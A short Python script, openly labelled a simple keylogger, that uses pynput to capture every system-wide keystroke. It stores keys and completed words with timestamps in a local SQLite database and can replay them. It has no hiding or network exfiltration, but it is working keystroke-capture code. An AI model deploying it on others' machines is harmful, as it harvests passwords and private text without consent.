#!/usr/bin/env python3
"""Simple keylogger.

Two tables are stored in the SQLite database:

- ``words``: one row per completed word (id, word, timestamp).
- ``keys``: one row per key event (id, key, timestamp), where ``key`` is
  the typed character (e.g. ``'h'``) or the special-key name
  (e.g. ``'backspace'``, ``'caps_lock'``, ``'space'``).

``replay(db_path)`` reads the recorded key events from the db and re-injects
them (via pynput's Controller), so backspaces, caps lock, etc. are replayed.
"""

import sqlite3
import sys
import time

from pynput import keyboard
from pynput.keyboard import Controller, Key, KeyCode

DEFAULT_DB = "keylog.db"


def init_db(path):
    conn = sqlite3.connect(path, check_same_thread=False)
    conn.execute(
        "CREATE TABLE IF NOT EXISTS words ("
        " id INTEGER PRIMARY KEY AUTOINCREMENT, "
        " word TEXT NOT NULL, "
        " timestamp REAL NOT NULL)"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS keys ("
        " id INTEGER PRIMARY KEY AUTOINCREMENT, "
        " key TEXT NOT NULL, "
        " timestamp REAL NOT NULL)"
    )
    conn.commit()
    return conn


def serialize_key(key):
    """Convert a pynput key to a storable string."""
    if key is None:
        return "unknown"
    if isinstance(key, keyboard.Key):
        return key.name
    char = getattr(key, "char", None)
    if char is not None:
        return char
    return "unknown"


def deserialize_key(s):
    """Map a stored key string back to a pynput key or KeyCode."""
    if len(s) == 1:
        return KeyCode.from_char(s)
    return Key[s]


class WordProcessor:
    """Turns key presses into completed words.

    A word is flushed when a space, Enter or Tab is pressed, or when a
    non-printable character arrives.
    """

    def __init__(self, on_word=None):
        self._current = []
        self._on_word = on_word

    def press(self, key):
        """Handle one key press.

        Returns True to keep the listener running, False to stop it.
        """
        if key == keyboard.Key.esc:
            return False
        if key == keyboard.Key.backspace:
            if self._current:
                self._current.pop()
            return True
        if key in (keyboard.Key.space, keyboard.Key.enter, keyboard.Key.tab):
            self.flush()
            return True
        char = getattr(key, "char", None)
        if char is not None:
            if char.isspace() or not char.isprintable():
                self.flush()
            else:
                self._current.append(char)
        return True

    def flush(self):
        word = "".join(self._current).strip()
        if word and self._on_word is not None:
            self._on_word(word)
        self._current = []


def capture(db_path):
    """Listen for keystrokes and store each completed word in the db."""
    conn = init_db(db_path)
    cur = conn.cursor()

    def record_key(key):
        cur.execute(
            "INSERT INTO keys (key, timestamp) VALUES (?, ?)",
            (serialize_key(key), time.time()),
        )
        conn.commit()

    def on_word(word):
        cur.execute(
            "INSERT INTO words (word, timestamp) VALUES (?, ?)",
            (word, time.time()),
        )
        conn.commit()

    proc = WordProcessor(on_word=on_word)

    def on_press(key):
        record_key(key)
        return proc.press(key)

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

    return conn


def replay(db_path):
    """Replay the recorded key events from the db.

    Reads the ``keys`` table in id order and re-injects each key via
    pynput's Controller (characters, backspace, caps lock, space, etc.).
    """
    conn = sqlite3.connect(db_path)
    cur = conn.execute("SELECT key FROM keys ORDER BY id")
    keys = [row[0] for row in cur.fetchall()]
    controller = Controller()
    for k in keys:
        key = deserialize_key(k)
        controller.press(key)
        controller.release(key)


def main():
    db_path = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_DB
    capture(db_path)
    # After capture, also show the replayed text (words joined by spaces).
    conn = sqlite3.connect(db_path)
    cur = conn.execute("SELECT word FROM words ORDER BY id")
    print(" ".join(row[0] for row in cur.fetchall()))


if __name__ == "__main__":
    main()
